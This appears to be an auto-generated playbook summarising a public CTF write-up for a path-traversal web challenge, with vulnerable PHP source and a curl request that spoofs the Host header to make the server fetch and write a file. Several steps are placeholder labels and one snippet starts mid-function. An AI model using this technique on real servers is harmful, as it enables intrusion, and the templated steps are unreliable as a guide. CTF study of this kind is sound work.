# Web 02

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9D9CD865713450F2`
> Repository: perfectblue/ctf-writeups
> Original path: 2020/whitehat-grandprix-2020/web02/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/whitehat-grandprix-2020/web02/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2020
**Difficulty:** 

## Description

Public 2020 write-up for Web 02.

## Concept

Reproduce the documented solution for Web 02 and recover the flag.

## Objective

Reproduce the documented solution for Web 02 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** Challenge is available at http://{target_ip}:81/

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```php
rotateImage('white', $degrees);
    } catch (Exception $e) {
        die('fail to rotate image');
    }
    @mkdir(dirname($src_file));
    @$img->writeImage($src_file);
}

function get_title() {
    global $post;
    echo $post['title'];
}

function get_body() {
    global $post;
    echo $post['body'];
}

function get_img_src() {
    global $post;
    $base_url = "http://" . $_SERVER['HTTP_HOST'];
    echo $base_url."/uploads/".$post['feature_img'];
}

function check_theme($theme) {
    if(!in_array($theme, scandir('./themes'))) {
        die("Invalid theme!");
    }
}

if (isset($_GET['post_id'])) {
    require_once('post_header.php');
    
    $post_id = $_GET['post_id'];
    global $post;
    $post = get_post($post_id);
    if (isset($_GET['theme'])) {
        $theme = $_GET['theme'];
    } else {
        $theme = 'theme1.php';
    }
    check_theme($theme);
    include('themes/'.$theme);
    echo("Edit image

    
    Degree
    
    
    Rotate
  ");
    require_once('post_footer.php');
}
else if (isset($_POST['post_id']) && isset($_POST['degree'])) {
    $post_id = $_POST['post_id'];
    rotate_feature_img($post_id, (int) $_POST['degree']);
    header("Location: /post.php?post_id=$post_id&theme=theme1.php");
} else {
    show_source('post.php');
}

require_once('footer.php');
?>
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```php
function rotate_feature_img($post_id, $degrees) {
    $post = get_post($post_id);
    $src_file = $post['feature_img'];
    $ext = strtolower(pathinfo($src_file, PATHINFO_EXTENSION));
    
    $src_file = "uploads/" . $src_file;
    if ( !file_exists( $src_file ) ) {
        $base_url = "http://" . $_SERVER['HTTP_HOST'];
        $src = $base_url. "/" . $src_file;
    } else {
        $src = $src_file;
    }
    try {
        $img = new Imagick($src);
        $img->rotateImage('white', $degrees);
    } catch (Exception $e) {
        die('fail to rotate image');
    }
    @mkdir(dirname($src_file));
    @$img->writeImage($src_file);
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```php
if (isset($_GET['theme'])) {
        $theme = $_GET['theme'];
    } else {
        $theme = 'theme1.php';
    }
    check_theme($theme);
    include('themes/'.$theme);
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl 'http://{target_ip}:81/post.php' -H 'Host: domain.com' --data 'degree=90&post_id=ZkXXHLCW'
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2020/whitehat-grandprix-2020/web02/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/whitehat-grandprix-2020/web02/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
